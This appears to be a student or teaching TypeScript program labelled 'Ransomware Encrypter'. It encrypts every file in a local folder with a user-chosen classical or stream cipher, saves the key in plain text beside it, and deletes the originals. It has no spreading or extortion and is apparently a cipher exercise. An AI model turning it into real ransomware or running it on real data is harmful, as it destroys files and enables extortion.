import * as fs from "fs";
import * as path from "path";
import * as readline from "readline";
import {
    Algorithm,
    algorithms,
    cesarEncrypt,
    vigenereEncrypt,
    railFenceEncrypt,
    permColonnesEncrypt,
    rc4Encrypt,
    chacha20Encrypt,
} from "./crypto";

// ═══════════════════════════════════════════════════════════════════════════
// 🔐 RANSOMWARE ENCRYPTER
// ═══════════════════════════════════════════════════════════════════════════

const rl = readline.createInterface({
    input: process.stdin,
    output: process.stdout,
});

function ask(question: string): Promise<string> {
    return new Promise((resolve) => rl.question(question, resolve));
}

const FOLDER_PATH = path.join(__dirname, "Folder");
const KEYS_PATH = path.join(__dirname, "Keys");

async function main() {
    console.log("╔════════════════════════════════════╗");
    console.log("║  🔐 RANSOMWARE ENCRYPTER v1.0         ║");
    console.log("╚════════════════════════════════════╝\n");

    // 1️⃣ Vérifier que les dossiers existent
    if (!fs.existsSync(FOLDER_PATH)) {
        console.error("❌ Dossier './Folder/' non trouvé !");
        process.exit(1);
    }

    if (!fs.existsSync(KEYS_PATH)) {
        fs.mkdirSync(KEYS_PATH, { recursive: true });
    }

    // 2️⃣ Lister tous les fichiers (sauf .encrypted et .key)
    const files = fs
        .readdirSync(FOLDER_PATH)
        .filter((file) => !file.endsWith(".encrypted") && !file.endsWith(".key"));

    if (files.length === 0) {
        console.log("⚠️  Aucun fichier .txt/.docx trouvé dans ./Folder/");
        console.log("📝 Créez des fichiers à chiffrer et réessayez.\n");
        process.exit(0);
    }

    console.log(`📁 Fichiers trouvés (${files.length}):`);
    files.forEach((f, i) => console.log(`   ${i + 1}. ${f}`));
    console.log();

    // 3️⃣ Afficher les algorithmes disponibles
    console.log("🔓 Algorithmes disponibles:");
    const algoList = Object.entries(algorithms) as [Algorithm, (typeof algorithms)[Algorithm]][];
    algoList.forEach((algo, i) => {
        const [key, val] = algo;
        console.log(`   ${i + 1}. ${val.name} (${key}) - ${val.description}`);
    });
    console.log();

    // 4️⃣ Choisir l'algorithme
    let algoChoice = await ask("Choisir l'algorithme (1-6) : ");
    const algoIndex = parseInt(algoChoice) - 1;

    if (algoIndex < 0 || algoIndex >= algoList.length) {
        console.error("❌ Choix invalide !");
        process.exit(1);
    }

    const [selectedAlgo, algoInfo] = algoList[algoIndex];
    console.log(`✅ Algorithme sélectionné: ${algoInfo.name}\n`);

    // 5️⃣ Demander la clé cryptographique selon l'algorithme
    let key = "";

    switch (selectedAlgo) {
        case "cesar":
            key = await ask("📌 Clé (nombre 1-25) : ");
            const shift = parseInt(key);
            if (isNaN(shift) || shift < 1 || shift > 25) {
                console.error("❌ La clé doit être entre 1 et 25 !");
                process.exit(1);
            }
            key = shift.toString();
            break;

        case "vigenere":
            key = await ask("📌 Clé (texte) : ");
            if (key.length === 0) {
                console.error("❌ La clé ne peut pas être vide !");
                process.exit(1);
            }
            break;

        case "railfence":
            key = await ask("📌 Nombre de rails (nombre) : ");
            const rails = parseInt(key);
            if (isNaN(rails) || rails < 2) {
                console.error("❌ Le nombre de rails doit être >= 2 !");
                process.exit(1);
            }
            key = rails.toString();
            break;

        case "permcolonnes":
            key = await ask("📌 Clé (texte, ex: SECRET) : ");
            if (key.length === 0) {
                console.error("❌ La clé ne peut pas être vide !");
                process.exit(1);
            }
            break;

        case "rc4":
            key = await ask("📌 Clé (texte) : ");
            if (key.length === 0) {
                console.error("❌ La clé ne peut pas être vide !");
                process.exit(1);
            }
            break;

        case "chacha20":
            key = await ask("📌 Clé (hex 64 caractères, ex: 0123456789...) : ");
            if (key.length === 0) {
                key = "0000000000000000000000000000000000000000000000000000000000000000";
            }
            break;
    }

    console.log();

    // 6️⃣ Chiffrer les fichiers
    console.log("🔐 Chiffrement en cours...\n");

    for (const file of files) {
        const filePath = path.join(FOLDER_PATH, file);
        const encryptedPath = path.join(FOLDER_PATH, file + ".encrypted");
        const metadataPath = path.join(KEYS_PATH, file + ".key");

        try {
            // Lire le fichier
            const content = fs.readFileSync(filePath, "binary");

            // Chiffrer selon l'algorithme
            let encrypted = "";

            switch (selectedAlgo) {
                case "cesar":
                    encrypted = cesarEncrypt(content, parseInt(key));
                    break;

                case "vigenere":
                    encrypted = vigenereEncrypt(content, key);
                    break;

                case "railfence":
                    encrypted = railFenceEncrypt(content, parseInt(key));
                    break;

                case "permcolonnes":
                    encrypted = permColonnesEncrypt(content, key, "X");
                    break;

                case "rc4":
                    encrypted = rc4Encrypt(content, key);
                    break;

                case "chacha20":
                    encrypted = chacha20Encrypt(content, key);
                    break;
            }

            // Sauvegarder le fichier chiffré
            fs.writeFileSync(encryptedPath, encrypted, "utf8");

            // Sauvegarder les métadonnées (algorithme + clé)
            const metadata = {
                algorithm: selectedAlgo,
                key: key,
                originalFile: file,
                encryptedAt: new Date().toISOString(),
            };
            fs.writeFileSync(metadataPath, JSON.stringify(metadata, null, 2), "utf8");

            // Effacer le fichier original
            fs.unlinkSync(filePath);

            console.log(`✅ ${file}`);
            console.log(`   → ${file}.encrypted`);
            console.log(`   → ${file}.key\n`);
        } catch (error) {
            console.error(`❌ Erreur lors du chiffrement de ${file}:`, error);
        }
    }

    console.log("╔════════════════════════════════════╗");
    console.log("║  🎯 CHIFFREMENT TERMINÉ !         ║");
    console.log("╚════════════════════════════════════╝\n");

    rl.close();
}

main().catch(console.error);
